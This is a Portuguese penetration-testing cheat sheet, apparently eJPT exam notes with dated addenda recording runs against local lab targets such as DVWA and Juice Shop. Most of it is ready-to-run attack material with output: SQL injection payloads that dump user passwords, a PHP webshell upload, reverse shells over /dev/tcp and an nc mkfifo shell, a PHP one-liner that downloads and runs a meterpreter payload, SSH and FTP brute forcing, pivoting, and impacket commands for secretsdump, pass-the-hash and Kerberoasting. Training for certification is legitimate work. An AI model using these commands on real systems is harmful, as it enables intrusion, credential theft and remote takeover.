SQLi atrás de login é o caso mais comum e o que mais trava. Sequência:
```bash
# 1) logar e pegar o cookie (Python, porque CSRF token exige ler a página antes)
python3 ~/LIBERTUS/ejpt/web_login.py -u http://IP/login.php -l admin -p password --extra "Login=Login"
# -> COOKIE_PARA_SQLMAP=PHPSESSID=abc123; security=low

# 2) sqlmap com a sessão
sqlmap -u "http://IP/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=abc123; security=low" --batch --dbs --threads=4
```
Resultado real de hoje no DVWA: 4 técnicas detectadas (boolean, error, time, UNION), DBMS
`MySQL >= 5.0 (MariaDB fork)`, banco `dvwa` listado.

Se sqlmap disser "not injectable": testar UNION na mão antes de desistir.
```bash
curl -s "http://IP/page?id=1' UNION SELECT 1,2,3-- -"
# contar colunas até a página parar de dar erro; depois:
curl -s "http://IP/page?id=1' UNION SELECT 1,user(),database(),4-- -"
```
Exemplo real (Juice Shop, funciona — sqlmap NÃO acha):
```bash
curl -s -G "http://localhost:3000/rest/products/search" \
  --data-urlencode "q=test')) UNION SELECT id,email,password,4,5,6,7,8,9 FROM Users--"
```

## F.5 john — formato certo ou ele "roda e não acha"

```bash
john --format=raw-md5      --wordlist=~/wordlists/pass/top10k.txt h.txt   # MD5 puro
john --format=nt           --wordlist=~/wordlists/pass/top10k.txt h.txt   # NTLM (Windows)
john --format=sha512crypt  --wordlist=~/wordlists/pass/top10k.txt h.txt   # /etc/shadow Linux
john --format=bcrypt       --wordlist=~/wordlists/pass/top10k.txt h.txt   # bcrypt
john --show h.txt                                                         # ver resultado
```
Hoje: 2 hashes MD5 do DVWA → `admin:password` em <1 s.
Se o `--format` estiver errado, john não reclama com clareza — só não acha nada. Na dúvida:
`john --list=formats | tr ',' '\n' | grep -i md5`.

## F.6 SSH nesta máquina (hydra não tem, estas três rotas têm)

```bash
# 1) ssh_brute.py — mais rápido (usa python do venv, senão falta paramiko)
~/venvs/pentest/bin/python ~/LIBERTUS/ejpt/ssh_brute.py -t IP -p 22 -l users.txt -P pass.txt -T 8

# 2) Metasploit ssh_login — abre sessão direto (VERBOSE true para ver o acerto)
msfconsole -q -x "use auxiliary/scanner/ssh/ssh_login; set RHOSTS IP; set USERNAME root; \
 set PASS_FILE /home/libertus/wordlists/pass/top10k.txt; set STOP_ON_SUCCESS true; \
 set VERBOSE true; run; exit"

# 3) nmap
nmap -p22 --script ssh-brute --script-args userdb=users.txt,passdb=pass.txt IP
```
Hoje: `msfadmin:msfadmin` achado em 0,1 s contra o lab em 127.0.0.1:2222.

---

# ADENDO 23/OUT — REVALIDAÇÃO DA VÉSPERA (tudo abaixo rodou hoje)

## G.1 hydra — o veredito correto não é "não presta", é "só onde ele tem módulo"
```bash
# FUNCIONA (testado hoje 18:08, alvo vsftpd 3.0.2 em 127.0.0.1:2121)
hydra -l msfadmin -P ~/wordlists/pass/top10k.txt -t 4 -f ftp://IP:21
# -> [21][ftp] host: IP  login: msfadmin  password: msfadmin   (1 s)

# NÃO FUNCIONA nesta máquina
hydra ... ssh://IP          # [ERROR] Compiled without LIBSSH
hydra ... rdp://IP          # idem

# HTTP-POST: só com F= explícito E confirmação na mão depois
hydra -l admin -P ~/wordlists/pass/top1000.txt IP -s 8080 http-post-form \
  "/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed"
# token CSRF (DVWA) quebra esse comando -> usar web_login.py + sqlmap/requests
```
Regra: **hydra que "achou" não é prova.** Confirmar sempre (`curl -i`, `ssh`, cliente do serviço).

## G.2 nmap — não misturar `-sV` com lista de scripts
Hoje `nmap -sV --script "ftp-anon,ftp-syst,ftp-vsftpd-backdoor"` disparou `vmware-version` e
`rpcinfo` (erro) numa porta FTP — ruído de version-detection. Faça em duas etapas:
```bash
nmap -Pn -sV -p 21 IP
nmap -Pn -p 21 --script ftp-anon,ftp-syst IP       # scripts puros, saída limpa
```
Os scripts moram em `/snap/nmap/5432/usr/share/nmap/scripts` (o caminho `/snap/nmap/current/share/...`
não existe). Teste de vida: `nmap --script-help http-enum`.

## G.3 SMB no lab — IPs e a verdade sobre MS17-010
```bash
nmap -Pn -p 445 --script smb-os-discovery,smb-security-mode,smb-enum-shares 172.28.77.11
```
Resultado real hoje: host `SRVLEGACY`, workgroup `LAB`, SMB1 (NT1), signing off, guest READ/WRITE em
`publico` e `IPC$`, `financeiro`/`rh` sem acesso anônimo.
**Limite honesto:** é Samba, não Windows — `smb_ms17_010` responde "does NOT appear vulnerable"
(correto). EternalBlue só se treina em Windows (HTB/Metasploitable3). No exame, se o 445 for Windows,
o fluxo do Cenário A vale integralmente; se for Samba, o alvo é enumeração + creds fracas.

## G.4 Python do lab — a regra que quebra scripts
```bash
~/venvs/pentest/bin/python ~/LIBERTUS/ejpt/web_login.py -u http://IP/login.php -l admin -p password
# instalar algo NO VENV (não existe bin/pip):
uv pip install --python ~/venvs/pentest/bin/python <pacote>
```
`pip3` do PATH instala no Python 3.14 do Hermes — não no venv. `python3` puro não tem paramiko/requests.

## G.5 tempos reais medidos hoje (para não travar no exame)
| Ação | Tempo |
|---|---|
| `nmap -sV -p- -T4` num host de lab | 1–4 min |
| `gobuster` common.txt (4.750) | ~15 s |
| `sqlmap --dbs` autenticado | ~40 s |
| hydra FTP 10k senhas, 1 user | ~2–5 min |
| `smb-enum-shares` | ~35 s (script pesado) |

## G.6 Web → RCE: upload de webshell validado hoje (ponta a ponta)
```bash
printf '<?php system($_GET["c"]); ?>' > /tmp/shell.php
curl -s -b "PHPSESSID=XXX; security=low" \
  -F "uploaded=@/tmp/shell.php;type=image/jpeg" -F "Upload=Upload" \
  http://IP/vulnerabilities/upload/
curl -s "http://IP/hackable/uploads/shell.php?c=id"        # -> uid=33(www-data)
# reverse (URL-encode o comando):
# bash -c 'bash -i >& /dev/tcp/LHOST/4444 0>&1'
nc -lvnp 4444
```
Hoje a conexão voltou e o shell respondeu `id`, `hostname` e `pwd`. Botão é `Upload` (U maiúsculo).

---

# ADENDO 12/NOV — PIVOTING VALIDADO PONTA A PONTA (e as 3 armadilhas medidas)

Este é o único bloco do cheatsheet em que a cadeia inteira foi **provada com IP de origem**,
não só "o comando rodou sem erro". Leia antes do exame: pivoting é obrigatório no eJPT.

## H.1 — `autoroute` SÓ funciona com meterpreter

Medido hoje, mensagem literal do msf:

```
[!] SESSION may not be compatible with this module:
[!]  * incompatible session type: shell. This module works with: meterpreter.
```

Consequência prática: sessão de `ssh_login`, webshell ou `nc` é **shell**. Nela, `autoroute` recusa.

```bash
# caminho certo: ter meterpreter primeiro
sessions -l                  # confirme Type = meterpreter
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 10.10.20.0
set NETMASK 255.255.255.0
run                          # -> [+] Route added to subnet 10.10.20.0/255.255.255.0
route print                  # prova visual da rota
```

## H.2 — `route add` em sessão shell ACEITA a rota e NÃO roteia TCP

Isso custa o exame inteiro se você confiar no "Route added". Medido hoje:

```
route add 172.20.0.0 255.255.0.0 1
[*] Route added                # <-- mentira operacional
```

O tráfego continuou saindo **do IP do atacante**, não do pivô (confirmado no log do alvo).
Regra: **rota só vale em meterpreter.** Em shell, o que funciona é:
- usar o próprio shell como cliente (`curl`/`wget` de dentro dele), ou
- subir meterpreter naquele host, ou
- `ssh -D` se você tiver credencial SSH **e** o sshd permitir forwarding (ver H.4).

## H.3 — `socks_proxy` + proxychains: funciona, mas nmap snap não é injetado

Depois de `autoroute` com meterpreter:

```bash
# no msfconsole, com a sessão em background
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set SRVPORT 1080
set VERSION 5
run -j
```

Teste que **prova** o túnel (não só "conectou"):

```bash
proxychains4 curl -s http://172.20.0.3:8081/     # -> corpo da resposta
proxychains4 nc -zv -w3 172.20.0.3 8081          # -> OK
```

Resultado medido: no log do alvo interno, a conexão apareceu como **`172.20.0.4`** (o pivô),
não `172.20.0.1` (o atacante). **É essa comparação de IP que prova o pivô — faça sempre.**

⚠️ **nmap nesta máquina é snap** → o `LD_PRELOAD` do proxychains não entra no binário confinado.
O scan "passa" e sai direto do atacante (log mostrou `172.20.0.1`). No **Kali do exame isso não
acontece** (nmap normal, proxychains funciona). Para treinar aqui: use `curl`/`nc` pelo proxy,
ou o scanner do próprio msf (`auxiliary/scanner/portscan/tcp`), que respeita a rota.

## H.4 — `ssh -D` no sshd do linuxserver: bloqueado por padrão

```
channel 2: open failed: administratively prohibited: open failed
```

`AllowTcpForwarding` vem desligado nessa imagem. Num alvo real com SSHD padrão, o pivô por SSH é
o mais rápido que existe:

```bash
sshpass -p 'senha' ssh -D 1080 -N -f user@IP        # SOCKS5 na 1080
proxychains4 nmap -sT -Pn -p- 10.10.20.10           # tudo pelo túnel
```

Se aparecer "administratively prohibited": o forwarding está desligado — não insista, use meterpreter.

## H.5 — `portfwd` (meterpreter) — acesso a UM serviço interno

```bash
# dentro do meterpreter (sessão do host de borda)
portfwd add -L 127.0.0.1 -l 8080 -r 10.10.20.10 -p 80
portfwd list
curl http://127.0.0.1:8080          # serviço interno via localhost do atacante
```

`portfwd` é alternativa ao SOCKS quando você quer **um** serviço (RDP, HTTP, SMB), sem configurar proxy.
Não testado nesta máquina hoje (só `autoroute`+`socks_proxy`); a sintaxe é a padrão do meterpreter.

## H.6 — Receita completa do pivô (copiar na ordem)

```bash
# 1) foothold com meterpreter (web RCE, exploit, handler)
# 2) descobrir a rede interna
run get_local_subnets                    # ou: ipconfig / ifconfig no meterpreter
# 3) rota
use post/multi/manage/autoroute
set SESSION 1
set SUBNET 10.10.20.0
set NETMASK 255.255.255.0
run
route print
# 4) proxy para ferramentas externas
use auxiliary/server/socks_proxy
set SRVPORT 1080
set VERSION 5
run -j
# 5) scan interno
proxychains4 nmap -sT -Pn -p- 10.10.20.10
# 6) acesso direto a um serviço
#    no meterpreter: portfwd add -L 127.0.0.1 -l 8080 -r 10.10.20.10 -p 80
```

## H.7 — Detalhe do lab: DVWA não tem wget/curl

Para baixar payload no DVWA (RCE por command injection), o container só tem PHP e Perl:

```bash
php -r 'file_put_contents("/tmp/m",file_get_contents("http://172.30.0.1:8899/m.elf"));'
chmod +x /tmp/m && nohup /tmp/m >/dev/null 2>&1 &
```

Foi assim que a sessão meterpreter de hoje abriu. Em alvo real, `wget`/`curl` normalmente existem.

## H.8 — hydra FTP revalidado

```bash
hydra -L users.txt -P passes.txt -t 4 -f 127.0.0.1 -s 2121 ftp
# -> [2121][ftp] host: 127.0.0.1  login: msfadmin  password: msfadmin   (1 s)
```

FTP é o módulo do hydra que funciona aqui. SSH/RDP **não** (sem módulo compilado) — no Kali do exame sim.


# ADENDO 16/NOV — RE-MEDIDO NA VÉSPERA (tudo abaixo rodou hoje, 11:09–11:15)

Contexto: o voucher é comprado amanhã. Nada abaixo é suposição — cada linha saiu de execução real
nesta máquina, contra o lab oficial (`bash ~/LIBERTUS/ejpt/lab_up.sh`).

## I.1 — Versões exatas de hoje (mudou algo desde 23/out)

| Ferramenta | Versão medida | Mudança |
|---|---|---|
| nmap | **7.993** | subiu de 7.992 — e isso consertou o `ssh-brute` (ver I.2) |
| msfconsole | **6.4.126-dev** (snap) | banco de pé |
| hydra | 9.8dev (`/usr/local/bin/hydra`) | mesmo build sem libssh/openssl/freerdp |
| gobuster | 3.8.2 | ok |
| sqlmap | 1.8.12#pip (avisa "outdated", funciona) | ok |
| nc | OpenBSD 1.226 (Debian patchlevel) | sem `-e` |
| john | 1.9.0-jumbo-1 bleeding (AVX-512) | abre hash sha512crypt |
| openvpn | 2.6.19 | **essencial**: é como se conecta na VPN do lab INE |

Presentes também: `searchsploit`, `sshpass`, `tcpdump`, `nuclei`, `ffuf`, `subfinder`.
**Ausentes**: `burp`, `wireshark`, `ncrack`, `medusa`. No Kali da INE existem.

## I.2 — `nmap --script ssh-brute` AGORA FUNCIONA (o pitfall antigo caducou)

O registro de outubro dizia que ssh-brute "quebra com nse_restore WAITING_TO_RUNNING". Em 7.993,
com listas pequenas, roda limpo e acha credencial em ~1 s. **Este é o substituto direto do hydra SSH.**

```bash
# ATENÇÃO: nmap é snap -> userdb/passdb OBRIGATORIAMENTE dentro de $HOME.
# Em /tmp ele nem abre o arquivo: "Invalid usernames iterator: .../tmp/users.txt: No such file or directory"
printf "msfadmin\n"                    > ~/LIBERTUS/ejpt/wordlists/ejpt_ssh_users.txt
printf "errada\nmsfadmin\n"            > ~/LIBERTUS/ejpt/wordlists/ejpt_ssh_pass.txt

nmap -p 2222 -Pn --script ssh-brute \
  --script-args userdb=/home/libertus/LIBERTUS/ejpt/wordlists/ejpt_ssh_users.txt,passdb=/home/libertus/LIBERTUS/ejpt/wordlists/ejpt_ssh_pass.txt \
  127.0.0.1
# -> |     msfadmin:msfadmin - Valid credentials
#    |_  Statistics: Performed 2 guesses in 1 seconds, average tps: 2.0
```

Limite honesto: com `rockyou.txt` inteiro (14,3 M linhas) o NSE pode estourar o bug de fila que o
registro de outubro descreve. Usar `/usr/share/wordlists/rockyou.txt` só fatiado
(`head -5000`) ou `~/wordlists/pass/top10k.txt`. Ordem de preferência para SSH no exame:
**msf `ssh_login` (abre sessão) → ssh-brute (só confirma) → sshpass em loop**.

## I.3 — Hidra: matriz de módulos medida um por um (16/nov)

Cada linha foi testada individualmente (não é o resumo do `-h`):

```
ftp            OK      <- validado achando msfadmin:msfadmin no 2121
http-get       OK
http-post-form OK      <- cuidado: falso positivo em form com CSRF (regra §F.1)
mysql          OK
telnet         OK
ssh            FALTA   [ERROR] Compiled without LIBSSH v0.4.x support
smb            FALTA   [ERROR] Compiled without OPENSSL support
rdp            FALTA   [ERROR] Compiled without FREERDP support
```

No Kali da INE todos existem. **Aqui**, para ssh/smb/rdp, usar Metasploit (I.4) ou ssh-brute (I.2).
Sem sudo não dá para consertar (`sudo` pede senha; `libssh-dev` está disponível no apt, mas o
rebuild exige root). Não gastar tempo nisso na véspera.

## I.4 — MSF `ssh_login`: abre sessão de verdade (validado hoje)

```bash
msfconsole -q -x "use auxiliary/scanner/ssh/ssh_login; \
 set RHOSTS 127.0.0.1; set RPORT 2222; set USERNAME msfadmin; \
 set PASS_FILE /home/libertus/LIBERTUS/ejpt/wordlists/ejpt_ssh_pass.txt; \
 set STOP_ON_SUCCESS true; set VERBOSE true; run; exit -y"
# -> [+] 127.0.0.1:2222 - Success: 'msfadmin:msfadmin' 'uid=1000(msfadmin) ...'
# -> [*] SSH session 1 opened (127.0.0.1:40441 -> 127.0.0.1:2222)
```

`PASS_FILE` **não** pode apontar para `/usr/share` (o snap do msf não lê) — usar `~/wordlists/pass/top10k.txt`.
E `exit` trava com sessão aberta: `exit -y`.

## I.5 — Wordlists: inventário real (medido, não herdado)

O que **não** existe nesta máquina (não perder tempo procurando):

```
/usr/share/wordlists/dirb/          -> diretório VAZIO
/usr/share/seclists/                -> só pastas vazias (Discovery/Web-Content, Passwords, ...)
```

O que existe e serve:

| Caminho | Linhas | Uso |
|---|---|---|
| `/usr/share/wordlists/common.txt` | 4.750 | dirb comum — gobuster rápido |
| `/usr/share/wordlists/rockyou.txt` | 14.344.391 | senhas (fatiar para ssh-brute) |
| `~/wordlists/web/directory-list-2.3-medium.txt` | 220.559 | gobuster web pesado |
| `~/wordlists/web/directory-list-2.3-small.txt` | — | gobuster web rápido |
| `~/wordlists/web/raft-small-words.txt` | — | primeira passada (validado hoje no DVWA) |
| `~/wordlists/web/subdomains-5000.txt` | — | vhost |
| `~/wordlists/pass/top1000.txt` | 1.000 | hydra/msf (aceito pelo snap) |
| `~/wordlists/pass/top10k.txt` | 10.000 | hydra/msf |
| `~/wordlists/pass/500-worst.txt` | 500 | teste instantâneo |
| `~/wordlists/user/top-usernames.txt` | — | `-L` do hydra |

No Kali da INE os caminhos são outros (`/usr/share/wordlists/dirb/common.txt`, rockyou `.gz`).
Lá, `gunzip /usr/share/wordlists/rockyou.txt.gz` antes do primeiro uso.

## I.6 — Disco: 99% (1,2 GB livres)

Não baixar imagem Docker, seclists completo (~2 GB) nem compilar nada hoje/amanhã.
O exame roda no Kali da INE — esta máquina é apoio, não precisa de arsenal novo.

## I.7 — Nuance de SMB que evita pânico no cenário A

`nmap --script smb-vuln-ms17-010` contra Samba (o lab de treino, 172.28.77.11) **não imprime
"VULNERABLE" nem "NOT VULNERABLE" — não imprime nada**. Só Windows retorna veredito.
Silêncio em Samba ≠ seguro; e "VULNERABLE" só aparece em Windows sem patch.
Quando não houver veredito, o caminho é `smb-vuln-ms08-067` + tentativa do módulo + leitura do erro.

---

# K. ADENDO 19/DEZ — IMPACKET (novo) + smbclient RESTAURADO (executado hoje, 11:08–11:20)

Tudo nesta seção foi **rodado de verdade** nesta máquina hoje. Nada aqui é "deveria funcionar".

## K.1 — O arsenal ganhou 3 peças que faltavam

| Peça | Onde | O que resolve |
|---|---|---|
| **impacket 0.13.1** | `~/venvs/pentest/bin` (já existia) + atalhos `~/bin/*-impacket` | SMB1, psexec, wmiexec, secretsdump, smbserver, AS-REP/Kerberoast, MSSQL |
| **smbclient 4.19.5** | `~/bin/smbclient` (+ `rpcclient`, `smbtree`, `smbget`) | enumeração SMB no estilo que cai na prova (`-L`, `-N`, `use`, `get`) |
| **`lab_health.py`** | `~/LIBERTUS/ejpt/lab_health.py` | checa e **conserta** o lab em 1 comando (ver K.7) |

Atalhos já criados em `~/bin/` (não precisa lembrar do caminho do venv):
`smbclient-impacket`, `psexec-impacket`, `wmiexec-impacket`, `smbexec-impacket`,
`secretsdump-impacket`, `smbserver-impacket`, `GetNPUsers-impacket`.

## K.2 — A regra que evita perder tempo no cenário A: **SMB1 morreu no smbclient**

O Samba 4.19 **removeu o cliente SMB1**. `smbclient -m SMB1` responde:
`WARNING: Ignoring invalid value 'SMB1' for parameter 'client max protocol'`
e em alvo SMB1-only (o `smb-legacy` 172.28.77.11) morre com
`NT_STATUS_CONNECTION_DISCONNECTED`, **mesmo com a senha certa**.

| Alvo | ferramenta certa |
|---|---|
| SMB2/SMB3 (Windows moderno, Samba novo) | `smbclient -L //IP -N` (nativo) |
| **SMB1-only** (Windows XP/2003, Samba antigo) | `smbclient-impacket -no-pass guest@IP` |

Usar `smbclient.py` do impacket — validado hoje contra 172.28.77.11:

```bash
smbclient-impacket -no-pass guest@172.28.77.11
# dentro do prompt:   shares        -> lista
#                     use publico   -> seleciona
#                     ls            -> lista arquivos
#                     get leia-me.txt
```

Resultado real: shares **publico, financeiro, rh, IPC$** e `leia-me.txt` (29 bytes) listado.

> Pegadinha medida: `-port` do `smbclient.py` **só aceita 139 ou 445**
> (`invalid choice: '4455'`). Porta fora do padrão → use `-target-ip` ou deixe pro smbclient nativo.
>
> Pegadinha medida (20/dez): **não** passa o share na linha de comando.
> `smbclient-impacket //172.28.77.11/publico` → `Connection error (...:445) Name or service not known`
> (ele engole `//IP/share` como se fosse hostname). O formato é `user@IP` e o share é comando
> dentro do mini-shell: `shares` → `use publico` → `ls`. Confirmado hoje: shares **publico, financeiro,
> rh, IPC$**.
>
> **`smb-vuln-ms17-010` calado não é veredito** (medido 20/dez no lab): contra Samba 4.19 ele
> imprime só `445/tcp open microsoft-ds`, sem linha "not vulnerable". Com `-d` aparece
> `WARNING: the server appears to be Unix` + `STATUS_INVALID_HANDLE ... likely patched`.
> Em Python/Windows ele grita `VULNERABLE`. Leitura certa: **se não há linha VULNERABLE, não é o alvo**
> — e este script sozinho nunca fecha diagnóstico; cruze com `nmap -p445 --script smb-security-mode`.

## K.3 — impacket: os comandos que caem na prova

```bash
# --- SMB: enumeração e dump remoto
smbclient-impacket -no-pass guest@IP                      # anonymous / null session
smbclient-impacket 'DOMINIO/user:senha@IP'                # autenticado
secretsdump-impacket 'DOMINIO/user:senha@IP'              # SAM/LSA/NTDS (hashdump sem meterpreter)
secretsdump-impacket -hashes :NTHASH user@IP              # pass-the-hash
secretsdump-impacket -sam sam -system system LOCAL        # offline, a partir de arquivos baixados

# --- Execução remota (quando o msf não vai ou a sessão é instável)
psexec-impacket 'user:senha@IP'                           # SYSTEM, sem ruído de upload
wmiexec-impacket 'user:senha@IP'                          # mais furtivo, sem binário
smbexec-impacket 'user:senha@IP'                          # cmd.exe via serviço

# --- AD (se o lab tiver DC; cai em questão de AD)
GetNPUsers-impacket 'DOMINIO/' -usersfile users.txt -dc-ip DC -no-pass -format hashcat   # AS-REP roast
GetUserSPNs-impacket 'DOMINIO/user:senha' -dc-ip DC -request                            # Kerberoast
lookupsid.py 'guest@IP'                                   # enumera SIDs/usuários por IPC$
rpcdump.py 'guest@IP'                                     # RPC endpoints

# --- MSSQL (cenário que aparece no eJPT v2)
mssqlclient-impacket 'sa:senha@IP' -windows-auth
#   SQL> xp_cmdshell 'whoami'      (se habilitado)

# --- Servir arquivo/SMB para o alvo (transferência e relay)
smbserver-impacket -smb2support -port 4455 SHARE ~/pasta   # NÃO precisa root em porta alta
#   no alvo Windows: \\LHOST@4455\SHARE\payload.exe
```

`smbserver-impacket` **sem `-port` falha com PermissionError** (445 < 1024, exige root — medido hoje).
Use `-port 4455`/`-port 4445` e mande o alvo acessar `\\LHOST:4455\SHARE`.

## K.4 — smbclient clássico (agora existe de novo) — o que a prova pede

```bash
smbclient -L //IP -N                        # lista shares (null session)
smbclient -L //IP -U 'user%senha'           # lista shares autenticado
smbclient //IP/share -N                     # entra no share
smbclient //IP/share -U user%senha -c 'ls; get arquivo.txt; put shell.aspx'
smbclient //IP/C$ -U 'Administrador%senha'  # admin share (Windows)
# dentro do prompt:  cd  ls  get  put  mget  mput  recurse ON  prompt OFF  exit
rpcclient -U '' -N IP                       # depois: enumdomusers / enumdomgroups / samdump2
smbtree -N                                  # árvore de workgroup — descobre hosts SMB
```
(aviso cosmético `Can't load /etc/samba/smb.conf` não impede nada.)

## K.5 — Validações reais desta noite (output que serve de referência)

**sqlmap no DVWA (com sessão), 3 técnicas confirmadas em 1 min:**
```bash
# coletar PHPSESSID + security=low do login (admin/password) e:
sqlmap -u "http://localhost:8080/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<id>; security=low" --batch --level=1 --risk=1 --dbms=MySQL --technique=BEU
# -> boolean-based blind  payload: id=1' OR NOT 1995=1995#
# -> error-based (FLOOR)   -> UNION query (2 colunas)
# -> back-end DBMS: MySQL >= 5.0 (MariaDB fork)
```
No exame: **primeiro pegar cookie/sessão, depois sqlmap.** Sem sessão o DVWA devolve login e o
sqlmap diz "não injetável" — não é o alvo que é seguro, é a sessão que falta.
Extrair: `--dbs` → `-D dvwa --tables` → `-D dvwa -T users --dump`.

**hydra http-post-form — rodou end-to-end num app de teste (achou admin:senha123 em 1 s):**
```bash
hydra -l admin -P wordlists/ejpt_ssh_pass.txt IP -s 8080 \
  http-post-form "/login:username=^USER^&password=^PASS^:F=Login failed"
# [8080][http-post-form] login: admin  password: senha123
```
Sintaxe: `caminho:campo1=^USER^&campo2=^PASS^:F=texto_de_falha`. `F=` = falha; `S=` = sucesso
(use `S=` quando a página de erro for desconhecida). Se o formulário tiver CSRF token, hydra
quebra (token muda por sessão) → nesse caso é POST manual ou Burp Intruder, **não** insista no hydra.

**Impacket SMB1 validado** contra `172.28.77.11` (shares + arquivo listados) — ver K.2.
**smbserver-impacket validado** em `-port 4455` com `smbclient -N -p 4455 //127.0.0.1/TEST`.

## K.6 — Nmap/versão de hoje (para citar com precisão se precisar)
`nmap 7.993` · `msfconsole 6.4.126-dev` (PostgreSQL **conectado**: `db_status` → Connected) ·
`hydra 9.8dev` (sem SSH/RDP — usar sshpass/msf) · `gobuster 3.8.2` ·
`sqlmap (snap, avisa "outdated" — irrelevante)` · `nc OpenBSD 1.226` (sem `-e`) ·
`john 1.9.0-jumbo` · `ffuf 2.1.0` · `nuclei 3.9.0` · `nikto 2.6.1` · `searchsploit` presente ·
`proxychains4` presente · `sshpass` presente.

## K.7 — Reparo do lab em 1 comando (o DVWA quebrou hoje — e eu consertei)

```bash
python3 ~/LIBERTUS/ejpt/lab_health.py          # checa e repara
python3 ~/LIBERTUS/ejpt/lab_health.py --check  # só diagnostica
```
O que ele conserta (foi exatamente o que estava quebrado hoje):
1. O **MariaDB dentro do container DVWA estava morto** → DVWA redirecionava para `/setup.php`
   e o login `admin:password` falhava. Fix: `docker exec libertus-dvwa service mysql start`.
2. O **banco `dvwa` nunca tinha sido criado** → `http://localhost:8080/setup.php` → botão
   **Create / Reset Database** (o `lab_health.py` faz o POST com o `user_token` sozinho).

Estado medido depois do reparo: DVWA login OK, página de SQLi OK, Juice Shop 200,
SSH 2222 aberto, FTP 2121 aberto, SMB legacy/modern/relayable UP.

## K.8 — Aviso de disco (não é detalhe: já derrubou serviço)
`df -h /` → **100% usado, ~556 MB livres** (85 GB de 90 GB). O MariaDB do DVWA morrer sem
espaço é o sintoma clássico. **Não instalar nada novo nem puxar imagem Docker** até o exame.
Se precisar liberar: `docker container prune` (~150 MB, só containers parados) e
`journalctl --user` / logs antigos são os alvos seguros.

---

# ADENDO 25/DEZ — REVALIDAÇÃO DE VÉSPERA (execução real, 19:55–20:00)

Nada foi reescrito: os §0..K continuam valendo. Confirmei hoje, rodando:
versões idênticas ao §K.6 (nmap 7.993 · msf 6.4.126-dev · hydra 9.8dev · gobuster 3.8.2 ·
sqlmap 1.8.12#pip · nc OpenBSD 1.226 · john 1.9.0-jumbo), lab inteiro no ar com `bash lab_up.sh`,
pivô revalidado ponta a ponta (§H.6 — prova no log do alvo: origem 172.20.0.4).

## K.9 — Armadilha de shell que custa 2 minutos: `--wordlist=~/...` NÃO expande

O bash só expande o `~` quando ele **abre a palavra**. Em `--wordlist=~/arquivo` o tilde fica
literal e a ferramenta responde `No such file or directory`.

```bash
john --wordlist=~/LIBERTUS/ejpt/wordlists/pass-10k.txt h.txt      # -> fopen: ~/... No such file
john --wordlist=/home/libertus/LIBERTUS/ejpt/wordlists/pass-10k.txt h.txt   # -> 1 hash cracked

# regra: em flag --x=... usar caminho absoluto; ou $HOME entre aspas:
john --wordlist="$HOME/LIBERTUS/ejpt/wordlists/pass-10k.txt" h.txt
```
Vale para `john`, `hydra -P`, `sqlmap --wordlist`, `gobuster -w` — toda flag com `=`.

## K.10 — john: o teste que prova que ele funciona (md5crypt)

```bash
h=$(openssl passwd -1 -salt xyz password)
printf 'admin:%s:0:0:root:/root:/bin/bash\n' "$h" > ~/jh.txt
john --format=md5crypt --wordlist=/home/libertus/LIBERTUS/ejpt/wordlists/pass-10k.txt ~/jh.txt
# -> Loaded 1 password hash (md5crypt, crypt(3) $1$ ... ) | 11.11g/s | password..mistress
john --show --format=md5crypt ~/jh.txt
# -> 1 password hash cracked, 0 left
```
`--format` é obrigatório quando o hash está colado na mão. Em dump de `unshadow` deixa o john adivinhar.
(Se o hash for `$1$` use `--format=md5crypt`; `bcrypt` = `bcrypt`; `$6$` = `sha512crypt`.)

## K.11 — hydra http-post-form no DVWA: o falso positivo confirmado de novo (25/dez)

```bash
hydra -l admin -p senha123 127.0.0.1 -s 8080 http-post-form "/login.php:username=^USER^&password=^PASS^:F=incorrect"
# -> [8080][http-post-form] host: 127.0.0.1 ... login: admin   password: senha123
```
A senha real do DVWA é `password`. Ou seja: **o hydra "achou" errado** (o token CSRF da página
quebra a detecção de falha). Confirmação obrigatória:
```bash
curl -si -c ~/cj.txt -d 'username=admin&password=password&Login=Login&user_token=<token>' http://localhost:8080/login.php
```
Regra que não muda: `hydra` apontou → **confirmar no cliente do serviço** antes de responder questão.

## K.12 — nc: o listener testado de verdade hoje
```bash
nc -lvnp 4449 &
printf "PROVA_NC_25DEZ\n" | nc 127.0.0.1 4449
# listener -> Listening on 0.0.0.0 4449 | Connection received on 127.0.0.1 39618 | PROVA_NC_25DEZ
```
`nc` local é OpenBSD (sem `-e`): reverse shell = `bash -i >& /dev/tcp/LHOST/4444 0>&1` ou
`rm -f /tmp/f; mkfifo /tmp/f; cat /tmp/f|/bin/sh -i 2>&1|nc LHOST 4444 >/tmp/f` (ver §6).







